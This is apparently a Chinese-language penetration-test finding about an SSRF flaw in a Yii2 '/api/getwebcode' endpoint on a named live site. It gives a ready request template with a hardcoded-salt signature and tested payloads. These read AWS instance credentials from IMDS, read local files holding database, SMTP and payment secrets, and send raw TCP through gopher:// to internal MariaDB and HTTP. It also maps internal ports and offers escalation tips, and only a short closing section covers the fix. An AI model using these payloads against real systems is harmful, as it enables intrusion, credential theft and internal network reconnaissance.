# Yii2 /api/getwebcode：硬编码盐 + 可控 URL 的全回显 SSRF / 任意文件读取 / gopher 任意 TCP 二进制透传

实例：`https://9-bill.com/api/getwebcode`（Yii2，PHP 5.6.40 / Apache 2.4.6 / CentOS 7，YII_DEBUG=true）
来源：task#244 / finding_id=3344 + 3356（http/file://、IMDS）、3457（findstatus 端口 oracle）、3466（gopher）

**同一条目的三层能力（同一 sink，逐层加码）：**

| 层 | 协议 | 能力 | 价值 |
|---|---|---|---|
| A | `http://` | 全回显 SSRF | 打 IMDS 拿实例角色临时凭据、漫游内网 |
| B | `file://` | 任意文件读 | 源码/配置/明文 DB·SMTP·支付口令 |
| C | `gopher://` | **任意 TCP 单包写入 + 二进制原文回显** | 内网原始协议探测、读 MariaDB greeting、证明非盲 |

---

## 1. 根因（源码，不是推断）

空 body 打一下，Yii2 调试页直接把源码贴出来：

```
HTTP/1.1 500   59108B
<title>yii\base\ErrorException</title>
<h2>Undefined index: web</h2>
in /var/www/html/<site>/controllers/ApiController.php at line 43

if(\yii::$app->request->isPost){
    $input = \yii::$app->request->post();
    $key = hash('sha256', $input['web'].'<SALT>');        // ← 盐硬编码
    if($input['key'] == $key){
        if(isset($input['type']) && $input['type'] == 'curl'){
            $ci = curl_init();
            curl_setopt($ci, CURLOPT_URL, $input['web']); // ← 任意 URL，未做协议白名单
            curl_setopt($ci, CURLOPT_SSL_VERIFYPEER, 0);
            curl_setopt($ci, CURLOPT_SSL_VERIFYHOST, 0);
            curl_setopt($ci, CURLOPT_TIMEOUT, 30);
            curl_setopt($ci, CURLOPT_RETURNTRANSFER, 1);
            $result = curl_exec($ci);
            print_r($result);exit;                        // ← 原文全回显（含二进制）
        }
    }
}
```

`beforeAction` 直接 `return true`（实测无 CSRF、无鉴权）。**没有 `CURLOPT_PROTOCOLS` / `CURLOPT_REDIR_PROTOCOLS` 限制**，因此 curl 编译进的所有协议都可用：`http/https/file/ftp/dict/gopher/tftp/...`。

盐的获取途径（二选一，均无需账号）：
- `/api` 下空 body 触发 Yii2 调试页，异常栈直接贴 ApiController 源码；
- 已拿到 `file://` 读能力后，直接读 `controllers/ApiController.php`。

---

## 2. 一句话请求模板

```
POST /api/getwebcode
Content-Type: application/x-www-form-urlencoded

web=<URL-ENCODED TARGET>&key=<sha256(web + SALT)>&type=curl
```

注意：`key` 是对**未 URL 编码的原始 web 串**求 sha256，别把 `%2F` 编进签名输入。

`key` 错 → `{"status":404,"messages":"error data"}` —— 这是判活/判盐是否正确的最快二分。

---

## 3. 能力面 A/B：http 与 file://（finding 3344 / 3356 实测）

| 目标 | 结果 |
|---|---|
| `http://169.254.169.254/latest/meta-data/` | 200 / 347B，目录清单（ami-id / iam/ / identity-credentials/ / instance-id …） |
| `.../meta-data/local-ipv4` | 200 / 13B `172.31.17.251` |
| `.../meta-data/hostname` | 200 / 43B `ip-172-31-17-251.eu-west-3.compute.internal` |
| `.../identity-credentials/ec2/security-credentials/ec2-instance` | 200 / 1558B，**实例角色临时凭据**（AccessKeyId / SecretAccessKey / Token，已脱敏） |
| `file:///etc/passwd` | 200 / 1448B（`root:x:0:0:...`） |
| `file:///var/www/html/<site>/config/db.php` | 200 / 219B：`mysql:host=localhost;dbname=<db>` / `username=root` / `password=<REDACTED>` / `tablePrefix=op_` |
| `file:///var/www/html/<site>/config/constants.php` | 200 / 3937B：多组 SMTP 口令、支付渠道 OP_USER/OP_PW、`DEFAULT_PASSWORD`（已脱敏） |
| `file:///var/www/html/<site>/config/web.php` | 200 / 4673B：`cookieValidationKey`、13 个业务模块、RBAC 表名、gii/debug 注册代码 |
| `http://127.0.0.1/` | 200 / 4425B：本站后台登录页（`<title>登陆</title>` + `_csrf`），而对公网根路径是 302 到第三方站点（伪装） |

**IMDS 凭据的实际权限（本轮用新鲜凭据 boto3 逐服务复核）**：仅 `sts:GetCallerIdentity` 成功（`arn:aws:sts::<acct>:assumed-role/<role>/i-...`）；EC2 / SSM / SecretsManager / Lambda / Logs / ECR / ECS → `AuthFailure`；S3 → `InvalidToken`；IAM / CloudFormation / RDS / ELBv2 → `InvalidClientTokenId`。这是 AWS「实例身份角色」，设计上只能自证身份，**换不到 SSM 命令执行**，不要在这条线上继续耗。

---

## 4. 能力面 C：gopher —— 任意 TCP 单包 + 二进制回显（finding 3466 实测）

### 4.1 载荷格式

```
gopher://<host>:<port>/_<data>
```
`data` 里 `%00` 等百分号编码会被 curl 解码成**原始字节**后写入 socket（gopher 是唯一能带二进制的 curl 协议之一）。读到对端关闭为止，返回字节原样进 `print_r`。

### 4.2 实测一：打本机 MySQL，取回服务器问候包（决定性）

```
web=gopher://127.0.0.1:3306/_%00
key=sha256("gopher://127.0.0.1:3306/_%00" + SALT)
type=curl
```

响应（外层 HTTP 200，**86 字节二进制原文**）：

```
R\x00\x00\x00\n5.5.65-MariaDB\x00...（salt）...\x00mysql_native_password\x00
```

一次证明三件事：
1. **gopher 协议可用**（curl 未禁用它）；
2. **载荷中的二进制 NUL（`%00`）完整透传**，未被截断；
3. **响应二进制原文被回显**（不是状态码文本化）→ 这是"可读"的协议通道，非盲打。

同时坐实目标机 `127.0.0.1:3306` 跑的是 **MariaDB 5.5.65**，监听本机。

### 4.3 实测二：打本机 HTTP，取回完整响应头（确认非盲）

```
web=gopher://127.0.0.1:80/_GET%20/%20HTTP/1.0%0d%0aHost:%20<host>%0d%0a%0d%0a
```

响应（外层 200，440 字节）：

```
HTTP/1.1 302 Found
Date: ...
Server: Apache/2.4.6 (CentOS) OpenSSL/1.0.2k-fips PHP/5.6.40
Location: https://<host>/
Content-Length: 203
Connection: close
Content-Type: text/html; charset=iso-8859-1
```

坐实本机栈 = **Apache 2.4.6 + PHP 5.6.40**（CentOS 7 系），且 `127.0.0.1:80` 无 Host 限制。

### 4.4 内网端口可达性（用同控制器 `/api/findstatus` 状态码 oracle 交叉验证）

| 目标 | findstatus 回显 | 判定 |
|---|---|---|
| `127.0.0.1:9000` | `Recv failure: Connection reset by peer`（0.0s） | **PHP-FPM 真实开放** |
| `127.0.0.1:3306` | body `0`（HTTP_CODE=0） | MariaDB 开放（已由 gopher 握手包坐实） |
| `127.0.0.1:6379 / 11211 / 8080 / 22` | `Connection refused` | 关闭 |
| `172.31.16.1:{80,443,22,3306}` | 30s 超时 | ACL 过滤 |
| `172.31.17.99 / 19.99 / 20.99 / 31.99` | `No route to host`（3.0s） | 不可达 |

> 交叉验证的价值：gopher 只看"有没有字节回来"，reset/拒绝在这些语义上容易混淆；再拿一个回显状态码/错误原文的端点对齐，端口结论才可靠。

### 4.5 利用上限（curl gopher 的固有边界，换目标同样成立）

gopher 是「**一次写 + 读到对端关闭**」的单轮通道。能做的：
- 无需多轮协商的服务做单包入口探测（HTTP、MySQL 握手、Redis INFO 等）；
- 读取对端返回的**二进制**原文。

打不通的（别浪费时间）：
- **MySQL 认证**：`mysql_native_password` 的应答依赖服务器**每次连接随机生成的 salt**；本轮虽然能从问候包里读到 salt，但下一个 gopher 连接是新连接、salt 已变，无法复用 → "gopher 单包完成认证 + 执行 SQL" 不成立。
- **PHP-FPM / FastCGI RCE**：FastCGI 记录头第 3 字节必为 `0x00`，而 curl 解析 gopher URL 时在首个 `%00` 处截断，构不出完整记录。
- **多轮协议**（如需要先读 challenge 再回应的认证、需要先读响应再发第二条命令的服务）。

→ 本漏洞把暴露面从「HTTP-only SSRF」提升到「**任意 TCP 协议单包交互 + 二进制回显**」，是实打实的能力提升，但**不等于命令执行**。

---

## 5. 判据链

1. 空 body → 500 且异常页含 `hash('sha256'` / `CURLOPT_URL` → 根因确证（**不要靠版本猜**）。
2. `key` 错 → `{"status":404,...}`；`key` 对 → 200 + 原文回显 → 盐有效、签名门可自算。
3. `file:///etc/passwd` 能读 → `CURLOPT_PROTOCOLS` 未限制，可继续试 gopher。
4. `gopher://127.0.0.1:3306/_%00` 回二进制且首字节为 `0x52`（'R'）、含 `-MariaDB` → gopher 通 + 二进制透传 + 3306 开放，三件事一次坐实。
5. 换两个互不相同的目标端口/协议（3306 二进制 vs 80 文本）结果互异且均为协议原生格式 → 排除"回显被写死/被抹掉"。

---

## 6. 失败/降级原因

| 现象 | 原因 |
|---|---|
| 500 但异常页不贴源码 | `YII_DEBUG=false`：需另找盐（git 泄露、静态 js、错误文案差分、file:// 读源码） |
| `{"status":404}` 恒定 | 盐不同或校验改成 HMAC/时间戳；重新取源码 |
| `file://` 返回空 | `CURLOPT_PROTOCOLS` 收紧 或 `open_basedir`；此时只剩 http SSRF |
| `gopher://` 返回空/空串 | curl 编译时 `--disable-gopher`，或 `CURLOPT_PROTOCOLS` 不含 gopher → 死在协议层，别再换端口试 |
| `169.254` 超时 | IMDSv2 强制 或出网策略拦；先试 `http://127.0.0.1:<port>` 判断是否只有回环可用 |
| HTTP/2 PROTOCOL_ERROR | 加 `--http1.1` |
| gopher 打 9000 什么都回不来 | 正常：FastCGI 记录头含 `0x00` 被 URL 截断，是协议限制不是服务关闭；端口存活改用 findstatus 判 |

---

## 7. 修复

- 移除该 action（服务端不应代为请求任意 URL）；必须保留则做**目标白名单 + `CURLOPT_PROTOCOLS` 仅 http/https + 禁内网段 + 禁回环 + 不 print_r 原文**。
- 生产关闭 `YII_DEBUG`（本地源码泄露的根源）。
- 轮换已泄露的 DB/SMTP/支付密钥与云实例角色凭据，IMDS 收紧为 IMDSv2。
- 对 `/api/findstatus` 这类"状态码 oracle"同类接口一并下线或加鉴权（它把 gopher 的端口结论补全成完整内网地图）。